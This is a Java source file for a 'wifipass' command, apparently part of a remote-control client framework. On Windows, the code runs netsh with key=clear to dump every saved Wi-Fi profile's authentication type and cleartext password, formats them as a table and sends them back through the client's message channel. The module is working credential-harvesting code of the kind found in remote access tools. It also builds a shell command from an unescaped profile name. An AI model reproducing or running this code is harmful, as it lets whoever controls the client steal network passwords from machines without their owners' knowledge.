package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.List;

public class ClientCommandWifiPass extends ClientCommand {

    public ClientCommandWifiPass() {
        super("wifipass");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (!System.getProperty("os.name").toLowerCase().contains("win")) {
            msg("> Este comando está disponível apenas no Windows.");
            return;
        }

        msg("> Extraindo senhas WiFi salvas...\n");

        List<String> profiles = getWifiProfiles();
        if (profiles.isEmpty()) {
            msg("Nenhum perfil WiFi encontrado.");
            return;
        }

        StringBuilder sb = new StringBuilder();
        sb.append(String.format("%-30s | %-20s | %s\n", "REDE", "AUTENTICAÇÃO", "SENHA"));
        for (int i = 0; i < 80; i++) sb.append("-");
        sb.append("\n");

        int found = 0;
        for (String profile : profiles) {
            String[] info = getWifiPassword(profile);
            if (info != null) {
                sb.append(String.format("%-30s | %-20s | %s\n", profile, info[0], info[1]));
                if (!info[1].equals("(sem senha)")) found++;
            }
        }

        sb.append("\n> Total: ").append(profiles.size()).append(" rede(s), ").append(found).append(" com senha");
        msg(sb.toString());
    }

    private List<String> getWifiProfiles() {
        List<String> profiles = new ArrayList<>();
        try {
            Process process = Runtime.getRuntime().exec("netsh wlan show profiles");
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), "CP850"));
            String line;
            while ((line = reader.readLine()) != null) {
                if (line.contains(":") && (line.contains("All User Profile") || line.contains("Perfil de Todos os"))) {
                    String profile = line.substring(line.indexOf(":") + 1).trim();
                    if (!profile.isEmpty()) {
                        profiles.add(profile);
                    }
                }
            }
            process.waitFor();
        } catch (Exception ignored) {
        }
        return profiles;
    }

    private String[] getWifiPassword(String profileName) {
        try {
            Process process = Runtime.getRuntime().exec("netsh wlan show profile name=\"" + profileName + "\" key=clear");
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream(), "CP850"));
            String line;
            String auth = "Desconhecida";
            String password = "(sem senha)";

            while ((line = reader.readLine()) != null) {
                if (line.contains("Authentication") || line.contains("Autentica")) {
                    auth = line.substring(line.indexOf(":") + 1).trim();
                }
                if (line.contains("Key Content") || line.contains("Conte")) {
                    if (line.contains(":")) {
                        password = line.substring(line.indexOf(":") + 1).trim();
                    }
                }
            }
            process.waitFor();
            return new String[]{auth, password};
        } catch (Exception e) {
            return null;
        }
    }
}
